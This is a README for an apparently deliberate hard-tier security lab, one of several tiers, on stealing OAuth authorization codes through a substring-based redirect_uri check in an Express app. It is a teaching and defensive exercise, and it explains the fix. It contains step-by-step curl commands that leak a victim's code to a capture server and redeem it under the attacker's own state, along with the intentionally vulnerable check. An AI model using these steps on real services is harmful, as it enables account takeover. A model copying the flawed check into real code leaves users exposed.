# OAuth Code Theft — Hard (redirect_uri Validation)

**Category:** 01-auth (Login/Signup)
**Stack:** Node.js / Express
**Difficulty:** Hard — state is genuinely session-bound now; the leak happens earlier in the flow

## Real-World Context

Mirrors real disclosed reports of OAuth authorization codes/tokens leaking via weak `redirect_uri` validation (a GSA bug bounty report on `login.fr.cloud.gov` stole OAuth tokens this exact way; GitLab paid $2,450 for "insufficient URL validation on RelayState"). Once a code leaks to an attacker's server, and state/code aren't cryptographically bound to each other, an attacker can redeem that leaked code under their own legitimately-issued state.

## Objective

The state fix from the medium tier holds — confirm that first. This app also lets `/login/google` accept a `redirect_uri` override (a "send me back here after login" convenience feature). Use it to leak a real victim's authorization code to your own server, then use it to log in as them.

Flag: `FLAG{oauth_csrf_hard_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 8803
```
Visit: `http://localhost:8803/login`

A `capture-server.py` companion script is included (same one used in the password-reset labs) to stand in for your own server catching the leaked code.

```bash
python3 capture-server.py 9003
```

## Tools to Use

- **Burp Suite** — build the malicious `/login/google?redirect_uri=...` link in Repeater, then simulate the "victim" completing it in a second browser profile.
- **capture-server.py** — catches the leaked authorization code.
- **curl** with two cookie jars — one for the "victim" completing a real login through your malicious link, one for the attacker's own separate session.

## Hints

1. Confirm medium's global-state trick fails here — state really is tied to the requesting session now.
2. `/login/google` has a `redirect_uri` query parameter. What does the app do with it, and how carefully does it check that value belongs to this app?
3. Craft a `redirect_uri` that contains the real host as a substring somewhere, but actually points to a server you control (`capture-server.py`).
4. Get a "victim" session to complete a real login through your crafted link — the authorization code will be delivered to your server instead of the real callback.
5. Separately, start your OWN normal login flow just far enough to get a valid `state` for your own session — you don't need to finish it. Then call `/oauth/callback` yourself using your own valid state, but with the victim's leaked code instead of your own.

## Curl Hints

```bash
# Terminal 1:
python3 capture-server.py 9003

# "Victim" (own cookie jar) clicks the malicious link — redirect_uri points at your capture server:
curl -s -i -c victim.txt \
  "http://localhost:8803/login/google?identity=victim@company.com&redirect_uri=http%3A%2F%2Flocalhost%3A9003%2Fcapture%3Ftrusted%3Dlocalhost%3A8803" \
  | grep -i location
# follow one more hop with -b/-c victim.txt — the final redirect lands on YOUR capture server with the code attached
# capture-server.py's terminal now shows the leaked code

# Attacker gets their own valid state (don't need to finish this flow):
curl -s -i -c attacker.txt "http://localhost:8803/login/google?identity=attacker@evil.com" | grep -i location
# extract the "state=" value from that Location header

# Redeem the victim's leaked code under your own valid state:
curl -s -b attacker.txt -c attacker.txt \
  "http://localhost:8803/oauth/callback?code=<victim's leaked code>&state=<your own state>"

curl -s -b attacker.txt http://localhost:8803/dashboard
```

## What's Actually Happening

```js
const requestedRedirect = req.query.redirect_uri || defaultRedirect;
const redirectUri = requestedRedirect.includes(TRUSTED_HOST) ? requestedRedirect : defaultRedirect;
```
The check is "does this string contain our hostname anywhere" — trivially satisfied by putting the trusted host in a query parameter of an entirely different domain. Combined with `state` and `code` not being bound to each other (state only proves who's making the callback request; the code just proves someone authorized some identity), a leaked code can be redeemed by anyone with any valid state of their own. Real fix: validate `redirect_uri` with a strict exact-match allowlist (parse it as a URL and compare the full origin, not a substring check) — and ideally, bind the issued code to the specific `state`/session it was issued alongside, so a leaked code can't be redeemed under a different session's state at all.
